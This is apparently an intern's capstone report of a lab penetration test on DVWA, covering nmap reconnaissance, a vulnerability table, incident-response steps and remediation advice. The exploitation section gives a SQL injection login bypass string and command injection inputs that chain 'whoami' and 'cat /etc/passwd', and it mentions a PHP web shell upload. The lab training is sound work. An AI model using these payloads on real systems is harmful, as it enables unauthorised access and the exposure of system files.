# 🏆 Task 5: Capstone Project & Incident Response

> **Intern:** Diwakar Chandra | **ID:** APSPL2632803  
> **Timeline:** Days 49–60 | **Final Submission**  
> **Program:** ApexPlanet Cybersecurity & Ethical Hacking Internship

---

## 🎯 Project Type
**Web Application Penetration Test** on DVWA (Damn Vulnerable Web App)

---

## 🔄 Methodology
```
Recon → Scanning → Exploitation → Post-Exploitation → Incident Response → Reporting
```

---

## 🔍 Reconnaissance
```bash
# Network discovery
nmap -sn 192.168.56.0/24

# Full scan
nmap -A 192.168.56.102

# Target fingerprint
# Web Server: Apache 2.2.8
# PHP: 5.2.4
# DB: MySQL 5.0.51a
# OS: Ubuntu 8.04 LTS
```

---

## 💥 Vulnerabilities Found

| ID | Vulnerability | Severity | CVSS |
|----|--------------|----------|------|
| V-01 | SQL Injection Login Bypass | 🔴 Critical | 9.8 |
| V-02 | SQL Injection Data Extraction | 🔴 Critical | 9.8 |
| V-03 | Remote File Inclusion | 🔴 Critical | 9.0 |
| V-04 | Command Injection | 🔴 Critical | 9.8 |
| V-05 | Stored XSS | 🟠 High | 8.0 |
| V-06 | CSRF | 🟠 High | 7.5 |
| V-07 | Local File Inclusion | 🟠 High | 7.3 |
| V-08 | Insecure File Upload | 🟠 High | 8.1 |
| V-09 | Missing Security Headers | 🟡 Medium | 5.3 |

---

## 💣 Exploitation

```bash
# SQL Injection Login Bypass
Username: admin'--
Password: anything
Result: Admin access without password!

# Command Injection
Input: 127.0.0.1; whoami
Result: www-data

Input: 127.0.0.1; cat /etc/passwd
Result: Full passwd file exposed!

# File Upload Shell
Upload: shell.php (disguised as image)
Result: Remote Code Execution!
```

---

## 🚨 Incident Response

```bash
# Detection
grep 'UNION SELECT' /var/log/apache2/access.log

# Containment
iptables -A INPUT -s 192.168.56.101 -j DROP
sudo a2dissite dvwa

# Eradication
rm /var/www/dvwa/hackable/uploads/shell.php
# Reset passwords, patch software

# Recovery
# Restore from clean backup
# Monitor logs 24 hours
```

---

## 🛡️ Recommendations

1. 🔴 Upgrade Apache, PHP, MySQL immediately
2. 🔴 Use Prepared Statements for all DB queries
3. 🔴 Remove default credentials
4. 🟠 Deploy WAF (ModSecurity)
5. 🟠 Add all security headers
6. 🟡 Enable SIEM monitoring
7. 🟡 Regular penetration testing

---

## 📊 Complete Internship Summary

| Task | Topic | Status |
|------|-------|--------|
| Task 1 | Foundation & Lab Setup | ✅ Done |
| Task 2 | Network Security & Scanning | ✅ Done |
| Task 3 | Web Application Security | ✅ Done |
| Task 4 | Exploitation & System Security | ✅ Done |
| Task 5 | Capstone & Incident Response | ✅ Done |

---

## 📌 Deliverables

| Deliverable | Status |
|-------------|--------|
| Capstone Report PDF | ✅ Completed |
| GitHub Repository | ✅ Completed |
| 12-min Final Video | ✅ Completed |

---

## 🏆 Internship Completed!
**Diwakar Chandra | APSPL2632803**  
**21 April 2026 – 19 June 2026**

*ApexPlanet Software Pvt. Ltd. | www.apexplanet.in*
